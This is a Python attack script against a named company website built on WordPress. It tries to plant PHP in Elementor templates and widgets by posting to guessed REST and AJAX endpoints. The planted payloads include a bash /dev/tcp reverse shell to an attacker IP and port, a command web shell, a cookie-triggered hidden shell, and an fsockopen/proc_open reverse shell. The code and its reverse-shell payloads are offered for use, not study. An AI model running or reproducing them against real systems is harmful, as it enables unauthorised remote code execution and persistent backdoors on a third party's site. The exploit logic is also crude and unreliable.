#!/usr/bin/env python3
"""
Tysons Limited - Elementor Template Injection Reverse Shell
"""

import requests
import json
import re
import time
import base64

class ElementorReverseShell:
    def __init__(self, target_url, ip, port):
        self.target = target_url
        self.ip = ip
        self.port = port
        self.session = requests.Session()
        
    def inject_shell_via_template(self):
        """Inject reverse shell via Elementor template"""
        
        # Create malicious template
        template_data = {
            "title": "System Admin Panel",
            "type": "page",
            "content": {
                "type": "widget",
                "widgetType": "html",
                "settings": {
                    "html": f"""<?php
                    // Reverse shell
                    if (isset($_GET['reverse'])) {{
                        system("bash -c 'bash -i >& /dev/tcp/{self.ip}/{self.port} 0>&1'");
                    }}
                    
                    // Web shell
                    if (isset($_GET['cmd'])) {{
                        echo "<pre>";
                        system($_GET['cmd']);
                        echo "</pre>";
                    }}
                    
                    // Hidden shell
                    if (isset($_COOKIE['shell'])) {{
                        system($_COOKIE['shell']);
                    }}
                    ?>
                    
                    <!--
                    // XSS payload to trigger shell
                    <script>
                    fetch('/?reverse=1');
                    fetch('/?cmd=whoami').then(r=>r.text()).then(console.log);
                    </script>
                    -->"""
                }
            },
            "page_settings": {
                "template": "elementor_canvas",
                "is_elementor": True
            }
        }
        
        # Try to create template
        endpoints = [
            f"{self.target}/wp-json/elementor/v1/templates",
            f"{self.target}/wp-json/elementor/v1/posts",
            f"{self.target}/wp-admin/admin-ajax.php?action=elementor_ajax&method=save_template",
        ]
        
        for endpoint in endpoints:
            try:
                response = self.session.post(endpoint, json=template_data)
                
                if response.status_code in [200, 201]:
                    data = response.json()
                    template_id = data.get('id') or data.get('template_id')
                    
                    if template_id:
                        print(f"[+] Template created: {template_id}")
                        
                        # Check if shell is accessible
                        shell_url = f"{self.target}/?elementor_library={template_id}"
                        test_response = self.session.get(shell_url)
                        
                        if test_response.status_code == 200:
                            print(f"[+] Shell accessible at: {shell_url}")
                            return shell_url
                            
            except Exception as e:
                pass
        
        return None
    
    def inject_shell_via_widget(self):
        """Inject reverse shell via Elementor widget"""
        
        # Common Elementor widget endpoints
        widget_endpoints = [
            f"{self.target}/wp-json/elementor/v1/widgets",
            f"{self.target}/wp-json/elementor/v1/globals",
            f"{self.target}/wp-admin/admin-ajax.php?action=elementor_ajax&method=render_widget",
        ]
        
        # Malicious widget
        widget_data = {
            "widgetType": "html",
            "settings": {
                "html": f"""<?php
                // One-liner reverse shell
                $sock=fsockopen("{self.ip}",{self.port});
                if($sock) {{
                    $descriptorspec=array(0=>$sock,1=>$sock,2=>$sock);
                    $process=proc_open("/bin/sh",$descriptorspec,$pipes);
                    if(is_resource($process)) {{
                        fwrite($pipes[0],"bash -i >& /dev/tcp/{self.ip}/{self.port} 0>&1\\n");
                        fclose($pipes[0]);
                        fclose($pipes[1]);
                        fclose($pipes[2]);
                        proc_close($process);
                    }}
                }}
                ?>"""
            }
        }
        
        for endpoint in widget_endpoints:
            try:
                response = self.session.post(endpoint, json=widget_data)
                
                if response.status_code in [200, 201]:
                    print(f"[+] Widget injected via: {endpoint}")
                    return True
                    
            except Exception as e:
                pass
        
        return False
    
    def execute(self):
        """Main execution"""
        
        print("="*60)
        print("🎯 Tysons Limited - Elementor Reverse Shell")
        print("="*60)
        print(f"Target: {self.target}")
        print(f"Listener: {self.ip}:{self.port}")
        print("="*60)
        
        print("\n[*] Attempting Elementor template injection...")
        shell_url = self.inject_shell_via_template()
        
        if shell_url:
            print(f"\n[+] Shell uploaded successfully!")
            print(f"[+] Shell URL: {shell_url}")
            print(f"[+] Use: {shell_url}?reverse=1")
            print(f"[+] Web Shell: {shell_url}?cmd=whoami")
        else:
            print("\n[*] Attempting widget injection...")
            if self.inject_shell_via_widget():
                print("\n[+] Widget injected with reverse shell!")
            else:
                print("[-] All Elementor injection attempts failed")

# Execute
if __name__ == "__main__":
    attacker_ip = "0.0.0.0"
    attacker_port = 4444
    
    shell = ElementorReverseShell("https://www.tysons.co.ke/properties", attacker_ip, attacker_port)
    shell.execute()
